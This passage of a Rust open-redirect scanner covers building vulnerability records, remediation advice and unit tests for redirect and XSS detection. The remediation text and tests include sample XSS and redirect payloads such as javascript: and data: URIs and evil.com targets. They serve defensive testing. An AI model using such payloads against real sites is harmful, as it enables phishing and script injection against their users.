                                    let mut vulns = vulnerabilities.lock().await;
                                    vulns.push(vuln);
                                }
                            }

                            // Check for iframe/frame redirect
                            if let Some(vuln) = scanner.analyze_frame_redirect(
                                &response.body,
                                &payload_info.payload,
                                &payload_info.description,
                                &test_url,
                                &param_name,
                            ) {
                                if !scanner.is_false_positive(&vuln, baseline) {
                                    found_vuln_local.store(true, Ordering::Relaxed);
                                    let mut vulns = vulnerabilities.lock().await;
                                    vulns.push(vuln);
                                }
                            }
                        }
                        Err(e) => {
                            debug!(
                                "Request failed for payload {}: {}",
                                payload_info.description, e
                            );
                        }
                    }
                }
            })
            .await;

        // Extract results
        let final_vulns = match Arc::try_unwrap(vulnerabilities) {
            Ok(mutex) => mutex.into_inner(),
            Err(arc) => arc.lock().await.clone(),
        };

        Ok(final_vulns)
    }

    /// Create a vulnerability record
    fn create_vulnerability(
        &self,
        url: &str,
        param_name: &str,
        payload: &str,
        description: &str,
        evidence: &str,
        severity: Severity,
        confidence: Confidence,
        category: &BypassCategory,
    ) -> Vulnerability {
        let verified = matches!(confidence, Confidence::High);
        let payload_lower = payload.to_lowercase();
        let evidence_lower = evidence.to_lowercase();

        // Check if this is a javascript:/data: XSS, not just open redirect
        let is_xss = payload_lower.starts_with("javascript:")
            || payload_lower.starts_with("data:")
            || evidence_lower.starts_with("javascript:")
            || evidence_lower.starts_with("data:")
            || evidence_lower.contains("javascript:")
            || evidence_lower.contains("data:text/html");

        let (vuln_type, vuln_category, cwe, cvss) = if is_xss {
            (
                format!("XSS via {} Redirect", if payload_lower.starts_with("javascript:") { "javascript:" } else { "data:" }),
                "XSS".to_string(),
                "CWE-79".to_string(),
                7.1_f32, // XSS CVSS
            )
        } else {
            let cvss = match severity {
                Severity::Critical => 9.1,
                Severity::High => 7.4,
                Severity::Medium => 6.1,
                Severity::Low => 3.7,
                Severity::Info => 2.0,
            };
            (
                "Open Redirect".to_string(),
                format!("Open Redirect - {}", category.as_str()),
                "CWE-601".to_string(),
                cvss as f32,
            )
        };

        let description_text = if is_xss {
            format!(
                "XSS vulnerability via redirect in parameter '{}': Attacker can execute JavaScript by redirecting to a javascript: or data: URI. {}",
                param_name, description
            )
        } else {
            format!(
                "Open redirect vulnerability in parameter '{}': {}",
                param_name, description
            )
        };

        Vulnerability {
            id: format!("{}_{}", if is_xss { "xss_redirect" } else { "open_redirect" }, uuid::Uuid::new_v4()),
            vuln_type,
            severity: if is_xss { Severity::High } else { severity },
            confidence,
            category: vuln_category,
            url: url.to_string(),
            parameter: Some(param_name.to_string()),
            payload: payload.to_string(),
            description: description_text,
            evidence: Some(evidence.to_string()),
            cwe,
            cvss,
            verified,
            false_positive: false,
            remediation: if is_xss { self.get_xss_remediation() } else { self.get_remediation(category) },
            discovered_at: chrono::Utc::now().to_rfc3339(),
                ml_confidence: None,
                ml_data: None,
        }
    }

    /// Get XSS-specific remediation advice
    fn get_xss_remediation(&self) -> String {
        r#"CRITICAL: XSS via Redirect Vulnerability

This is NOT just an open redirect - it's a Cross-Site Scripting (XSS) vulnerability!
The application allows redirection to javascript: or data: URIs, enabling arbitrary JavaScript execution.

**Immediate Actions:**
1. Block ALL javascript:, data:, and vbscript: URIs in redirect parameters
2. Implement strict URL validation with allowlist
3. Only allow http:// and https:// protocols

**Code Fix Example:**
```python
def safe_redirect(url):
    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https', ''):
        return redirect('/error')  # Block dangerous protocols
    if parsed.netloc and parsed.netloc not in ALLOWED_DOMAINS:
        return redirect('/error')  # Block external domains
    return redirect(url)
```

**Testing:** Verify these payloads are blocked:
- javascript:alert(document.domain)
- data:text/html,<script>alert(1)</script>
- JaVaScRiPt:alert(1) (case variations)"#.to_string()
    }

    /// Get remediation advice based on bypass category
    fn get_remediation(&self, category: &BypassCategory) -> String {
        let base_remediation = r#"CRITICAL: Open Redirect Vulnerability Remediation

1. **Use an Allowlist of Permitted Destinations**
   - Define a strict list of allowed redirect URLs/domains
   - Use exact string matching, not substring matching
   - Validate against the allowlist on every redirect

2. **Validate URLs Server-Side**
   ```python
   from urllib.parse import urlparse

   def is_safe_redirect(url, allowed_hosts):
       parsed = urlparse(url)
       # Reject if scheme is not http/https
       if parsed.scheme not in ('http', 'https', ''):
           return False
       # Reject if netloc (host) is present but not in allowlist
       if parsed.netloc and parsed.netloc not in allowed_hosts:
           return False
       # Reject protocol-relative URLs
       if url.startswith('//'):
           return False
       return True
   ```

3. **Use Indirect References**
   - Instead of: `/redirect?url=https://example.com`
   - Use: `/redirect?id=1` (where id maps to a predefined URL)

4. **Implement Content Security Policy**
   ```
   Content-Security-Policy: navigate-to 'self' https://trusted.com
   ```

5. **Show Warning Before External Redirects**
   - Display interstitial page for external URLs
   - Let users confirm they want to leave
"#;

        let specific = match category {
            BypassCategory::UnicodeBypass | BypassCategory::HomoglyphAttack => {
                r#"
6. **Unicode/Homoglyph-Specific Protections**
   - Normalize URLs using NFKC normalization before validation
   - Convert IDN domains to punycode before comparing
   - Use Unicode-aware URL parsing libraries
   - Consider rejecting URLs with unusual Unicode characters
   - Compare against known homoglyph character sets"#
            }
            BypassCategory::EncodingBypass | BypassCategory::DoubleEncoding => {
                r#"
6. **Encoding-Specific Protections**
   - Decode URLs fully before validation (handle double/triple encoding)
   - Validate AFTER all decoding is complete
   - Use a loop to decode until no changes occur
   - Reject URLs with unusual encoding patterns"#
            }
            BypassCategory::WhitelistBypass | BypassCategory::UserInfoAbuse => {
                r#"
6. **Whitelist Bypass Protections**
   - Validate the ENTIRE URL, not just parts of it
   - Check userinfo (@), path, query, and fragment
   - Use: domain == allowedDomain (not contains)
   - Reject URLs with userinfo (user:pass@host)"#
            }
            BypassCategory::OAuthBypass => {
                r#"
6. **OAuth/OIDC-Specific Protections**
   - Strictly validate redirect_uri against pre-registered URIs
   - Use EXACT string matching for OAuth redirects
   - Never allow wildcards in redirect_uri registration
   - Implement PKCE for additional OAuth security
   - Validate at both authorization and token endpoints"#
            }
            BypassCategory::HeaderInjection => {
                r#"
6. **Header Injection Protections**
   - Sanitize all user input for CRLF characters (\r\n)
   - Use framework-provided redirect functions
   - Never construct Location headers manually
   - Reject URLs containing %0d, %0a, or newlines"#
            }
            BypassCategory::ParserDifferential
            | BypassCategory::SlashManipulation
            | BypassCategory::BackslashTrick => {
                r#"
6. **Parser Differential Protections**
   - Use consistent URL parsing across all layers
   - Normalize URL format before validation
   - Reject URLs with unusual slash combinations
   - Convert backslashes to forward slashes
   - Test with multiple URL parser implementations"#
            }
            BypassCategory::DangerousProtocol | BypassCategory::DataUri => {
                r#"
6. **Protocol-Specific Protections**
   - ALLOWLIST only http:// and https:// protocols
   - Explicitly block: javascript:, data:, vbscript:, file:
   - Check protocol BEFORE any other validation
   - Be case-insensitive when checking protocols"#
            }
            BypassCategory::IPAddress => {
                r#"
6. **IP Address Protections**
   - Resolve hostnames and validate the IP
   - Block internal IP ranges (10.x, 172.16-31.x, 192.168.x)
   - Block localhost variants (127.x, 0.0.0.0, ::1)
   - Handle decimal/hex/octal IP representations
   - Block cloud metadata IPs (169.254.169.254)"#
            }
            _ => {
                r#"
6. **Additional Protections**
   - Log and monitor redirect patterns for anomalies
   - Consider warning users before external redirects
   - Implement rate limiting on redirect endpoints
   - Regular security testing for new bypass techniques"#
            }
        };

        format!(
            "{}{}

References:
- OWASP Open Redirect: https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html
- CWE-601: https://cwe.mitre.org/data/definitions/601.html
- PortSwigger: https://portswigger.net/web-security/ssrf",
            base_remediation, specific
        )
    }
}

/// Baseline response for false positive detection
struct BaselineResponse {
    status_code: u16,
    has_location_header: bool,
    body_length: usize,
}

// UUID generation helper
mod uuid {
    use rand::RngExt;

    pub struct Uuid;

    impl Uuid {
        pub fn new_v4() -> String {
            let mut rng = rand::rng();
            format!(
                "{:08x}-{:04x}-{:04x}-{:04x}-{:012x}",
                rng.random::<u32>(),
                rng.random::<u16>(),
                rng.random::<u16>(),
                rng.random::<u16>(),
                rng.random::<u64>() & 0xffffffffffff
            )
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detection_helpers::AppCharacteristics;
    use crate::http_client::HttpClient;
    use std::sync::Arc;

    fn create_test_scanner() -> OpenRedirectScanner {
        let http_client = Arc::new(HttpClient::new(30, 3).unwrap());
        OpenRedirectScanner::new(http_client)
    }

    #[test]
    fn test_enterprise_payload_count() {
        let scanner = create_test_scanner();
        let payloads = scanner.generate_enterprise_payloads("example.com");

        // Should have 1000+ enterprise-grade payloads
        assert!(
            payloads.len() >= 1000,
            "Should have at least 1000 payloads, got {}",
            payloads.len()
        );
        println!("Generated {} enterprise payloads", payloads.len());
    }

    #[test]
    fn test_evil_domain_variations() {
        let scanner = create_test_scanner();
        let domains = scanner.generate_evil_domains();

        // Should have many domain variations
        assert!(
            domains.len() >= 25,
            "Should have at least 25 domain variations, got {}",
            domains.len()
        );
    }

    #[test]
    fn test_protocol_variations() {
        let scanner = create_test_scanner();
        let protocols = scanner.generate_protocols();

        // Should have many protocol variations
        assert!(
            protocols.len() >= 40,
            "Should have at least 40 protocol variations, got {}",
            protocols.len()
        );
    }

    #[test]
    fn test_is_dangerous_redirect_external() {
        let scanner = create_test_scanner();
        assert!(scanner.is_dangerous_redirect("https://evil.com", "https://evil.com"));
        assert!(scanner.is_dangerous_redirect("//evil.com", "//evil.com"));
        assert!(scanner.is_dangerous_redirect("https://evil。com", "evil"));
    }

    #[test]
    fn test_is_dangerous_redirect_protocols() {
        let scanner = create_test_scanner();
        assert!(scanner.is_dangerous_redirect("javascript:alert(1)", "javascript:alert(1)"));
        assert!(scanner.is_dangerous_redirect("data:text/html,<script>", "data:"));
        assert!(scanner.is_dangerous_redirect("vbscript:msgbox", "vbscript:"));
    }

    #[test]
    fn test_is_dangerous_redirect_safe() {
        let scanner = create_test_scanner();
        assert!(!scanner.is_dangerous_redirect("/internal/page", "/internal/page"));
        assert!(!scanner.is_dangerous_redirect("/dashboard", "dashboard"));
    }

    #[test]
    fn test_extract_domain() {
        let scanner = create_test_scanner();
        assert_eq!(
            scanner.extract_domain("https://example.com/path"),
            "example.com"
        );
        assert_eq!(
            scanner.extract_domain("https://sub.example.com"),
            "sub.example.com"
        );
    }

    #[test]
    fn test_redirect_params_count() {
        let scanner = create_test_scanner();
        let params = scanner.get_redirect_params();
        assert!(
            params.len() >= 100,
            "Should have at least 100 param names, got {}",
            params.len()
        );
    }

    #[test]
    fn test_bypass_categories() {
        let scanner = create_test_scanner();
        let payloads = scanner.generate_enterprise_payloads("example.com");

        let categories: HashSet<_> = payloads.iter().map(|p| &p.category).collect();

        assert!(
            categories.iter().any(|c| **c == BypassCategory::Basic),
            "Missing Basic"
        );
        assert!(
            categories
                .iter()
                .any(|c| **c == BypassCategory::ProtocolRelative),
            "Missing ProtocolRelative"
        );
        assert!(
            categories
                .iter()
                .any(|c| **c == BypassCategory::EncodingBypass),
            "Missing EncodingBypass"
        );
        assert!(
            categories
                .iter()
                .any(|c| **c == BypassCategory::WhitelistBypass),
            "Missing WhitelistBypass"
        );
        assert!(
            categories.iter().any(|c| **c == BypassCategory::IPAddress),
            "Missing IPAddress"
        );
    }

    #[test]
    fn test_determine_severity() {
        let scanner = create_test_scanner();

        assert_eq!(
            scanner.determine_severity(&BypassCategory::DangerousProtocol, "javascript:alert(1)"),
            Severity::High
        );
        assert_eq!(
            scanner.determine_severity(&BypassCategory::Basic, "https://evil.com"),
            Severity::Medium
        );
    }

    #[test]
    fn test_category_names() {
        assert_eq!(BypassCategory::Basic.as_str(), "Basic External Redirect");
        assert_eq!(
            BypassCategory::DangerousProtocol.as_str(),
            "Dangerous Protocol Handler"
        );
        assert_eq!(BypassCategory::HomoglyphAttack.as_str(), "Homoglyph Attack");
    }
}
